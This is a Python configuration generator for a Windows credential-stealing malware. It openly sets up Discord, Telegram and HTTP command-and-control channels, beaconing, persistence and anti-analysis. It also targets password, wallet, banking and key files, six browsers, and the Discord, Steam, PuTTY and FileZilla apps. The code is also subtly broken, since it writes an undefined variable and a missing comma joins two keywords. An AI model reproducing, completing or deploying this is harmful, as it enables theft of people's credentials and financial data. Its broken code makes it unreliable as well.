# config.py - Enhanced Configuration Generator
import base64
import json
import os
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

# ============================================================================
# CONFIGURATION
# ============================================================================

SECRETS = {
    # C2 Configuration
    "C2_PRIMARY": {
        "type": "discord_webhook",
        "url": "YOUR_DISCORD_WEBHOOK_URL",
        "username": "System Monitor"
    },
    "C2_SECONDARY": {
        "type": "telegram_bot",
        "bot_token": "YOUR_TELEGRAM_BOT_TOKEN",
        "chat_id": "YOUR_CHAT_ID"
    },
    "C2_TERTIARY": {
        "type": "http_post",
        "url": "https://your-c2-server.com/api/upload"
    },
    
    # Encryption
    "ENCRYPTION_PASSWORD": "CHANGE_THIS_TO_A_STRONG_PASSWORD_123!@#$",
    
    # Beacon Settings
    "BEACON_INTERVAL": 60,  # seconds between check-ins
    
    # Persistence Settings
    "ESTABLISH_PERSISTENCE": True,
    
    # Anti-Analysis
    "ENABLE_ANTI_ANALYSIS": True,
}


# ============================================================================
# EXTENDED CONFIG
# ============================================================================

def get_runtime_config():
    """Get the full runtime configuration."""
    return {
        # Clipboard monitoring
        
        # File search settings
        "file_keywords": [
            "password", "secret", "key", "login", "account",
            "wallet", "private", "credential", "token", "auth",
            "bank", "credit", "card", "ssn", "social", "tax"
            ".rdp", ".key", ".pem", ".ppk", ".json", ".env",
            ".ini", ".cfg", ".conf", ".log", ".csv"
        ],
        "max_file_size_kb": 512,
        "search_paths": [
            os.path.expanduser('~\\Desktop'),
            os.path.expanduser('~\\Documents'),
            os.path.expanduser('~\\Downloads'),
        ],
        
        # Browser targets
        "steal_browsers": True,
        "browsers": ["chrome", "edge", "firefox", "brave", "opera", "vivaldi"],
        
        # App targets
        "steal_apps": True,
        "apps": ["discord", "steam", "putty", "filezilla"],
    }


# ============================================================================
def generate_config():
    """Generate encrypted configuration file."""
    # Derive encryption key from password
    password = SECRETS["ENCRYPTION_PASSWORD"].encode()
    salt = os.urandom(16)
    
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=480000  # OWASP recommended
    )
    key = base64.urlsafe_b64encode(kdf.derive(password))
    fernet = Fernet(key)
    
    # Build full config
    config_data = {
        "c2": SECRETS,
        "salt": base64.b64encode(salt).decode('utf-8'),
        "runtime": get_runtime_config(),
        "metadata": {
            "version": "2.0.0",
            "build_date": str(__import__('datetime').datetime.now()),
            "platform": "windows"
        }
    }
    
    # Save encrypted config
    with open("config.encrypted", "wb") as f:
        f.write(encrypted_config)
    
    # Print key info
    print("=" * 60)
    print("CONFIGURATION GENERATED SUCCESSFULLY")
    print("=" * 60)
    print(f"\nFernet Key (SAVE THIS!):\n{key.decode('utf-8')}")
    print(f"\nEncrypted config saved to: config.encrypted")
    print("\nAdd this key to build.py:")
    print(f'FERNET_KEY = "{key.decode("utf-8")}"')
    print("=" * 60)


if __name__ == "__main__":
    generate_config()
